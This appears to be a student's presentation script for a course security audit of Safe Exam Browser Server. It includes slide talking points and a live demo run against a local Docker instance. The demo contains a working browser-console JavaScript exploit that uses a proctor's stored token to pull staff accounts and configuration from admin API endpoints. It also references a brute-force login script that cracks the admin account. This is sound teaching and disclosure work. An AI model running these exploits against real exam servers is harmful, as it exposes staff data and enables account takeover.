# Presentation Run-of-Show (CSE731 — SEB Server Security)

## Before class (5 min, do once)
1. Start the stack:
   `cd seb-server-setup/docker/demo && docker compose up -d` → open `http://localhost/login` (wait for login page).
2. Seed the roster: `cd ../../../demo && bash seed_demo_data.sh`.
3. In Chrome, create the proctor (as super-admin / admin): User Account → Add →
   `proctor` / `Supervisor@123`, role **Exam Supervisor** → Save → Log out.
4. Pre-stage two Chrome windows: (A) logged out, ready to log in as proctor; (B) your slides full-screen.
5. Zoom browser to ~125%; make DevTools console font large.

## Slide-by-slide script (~10 min)

**1. Title —** "Our project tested Safe Exam Browser Server — the system universities use to run secure
online exams — end to end, and then we went looking for security flaws. The headline: we found a case
where the UI says you're blocked, but the API quietly says yes."

**2. What we tested —** "37 test cases, 83 runs. Functional testing passed 69 out of 69 across three
browsers, and our API suite passed all 13 checks. We tested five ways: browser E2E with Playwright,
database persistence, an API layer with Postman/Newman, a security audit, and a CI pipeline."

**3. Six findings —** "Six security findings. Five are low-to-medium — session and config issues — but
one is a confirmed High: Broken Function-Level Authorization. We also documented what's done right, so
this is a balanced audit, not just a list of complaints."

**4. VULN-01 (the headline) —** "Here's the bug. A low-privilege proctor opens an admin page — the UI
returns 403, 'not allowed.' But the exact same account, calling the API directly, gets 200 OK and the
full data. Authorization was only ever checked in the frontend, never at the Spring Boot API. OWASP
A01, CWE-285, High."

**5. Attack chain —** "On its own this leaks every staff identity and exam config — a privacy breach.
Chained with the missing login rate-limit and a weak password, it becomes full server admin. One missing
check turns an invigilator into a server-wide threat. Let me show you the first two steps live."

**6. Live demo —** [switch to browser] run Act 1 + Act 2 (below).

**7. The fix —** "The lesson: UI security is not API security. The fix is one line per endpoint —
enforce the role check at the API. Add rate-limiting, revoke tokens on logout, set the headers. We tested
it two ways and reported it with honest severities. Thank you."

## The live demo (Act 1 + Act 2)

**Act 1 — the UI blocks the proctor**
1. Log in as `proctor` / `Supervisor@123`. Note the menu only shows Exams + Monitor.
2. In the address bar type **`localhost/institution`** → Enter → **403 "You are not allowed."**
3. F12 → Application → Local Storage → `http://localhost` → point at `auth___sebAccessToken`, 0 cookies.
   Say: "A proctor can't even open this page."

**Act 2 — the API hands over everything**
4. F12 → Console tab (if asked, type `allow pasting`). Paste:
```js
const raw = localStorage.getItem('auth___sebAccessToken');
let t; try { t = JSON.parse(raw).access_token; } catch (e) { t = raw; }
const api = p => fetch('/api/admin-api/v1' + p, { headers: { Authorization: 'Bearer ' + t } });
async function show(path, pick) {
  const r = await api(path); let d = {}; try { d = await r.clone().json(); } catch (e) {}
  console.log('%c' + path + ' -> HTTP ' + r.status + (r.status===200?' LEAKED':' blocked'),
              r.status===200?'color:#f87171;font-weight:bold':'color:#22c55e;font-weight:bold');
  const rows = d.content || (Array.isArray(d)?d:[]);
  if (rows.length && pick) console.table(rows.map(pick));
}
(async () => {
  await show('/useraccount',        u => ({ username:u.username, name:(u.name||'')+' '+(u.surname||''), roles:(u.userRoles||[]).join(','), inst:u.institutionId }));
  await show('/institution',        i => ({ id:i.id, name:i.name, active:i.active }));
  await show('/configuration-node', c => ({ id:c.id, name:c.name, type:c.type }));
  await show('/certificate');
})();
```
5. Read it out: `/useraccount -> 200 LEAKED` + the full staff table; `/institution` + `/configuration-node`
   → 200; `/certificate` → 403 (the contrast).
   Closing line: "Same browser, same account the UI just blocked — one line of JavaScript pulls the entire
   platform's user list from the API. The 403 was only in the frontend."

## Optional Act 3 (only if time + you rehearsed)
`DELAY=2 bash bruteforce_demo.sh` — 12 rejected logins with no lockout, then cracks `admin`. Frame it as
"no rate-limiting + weak password," not magic recovery.
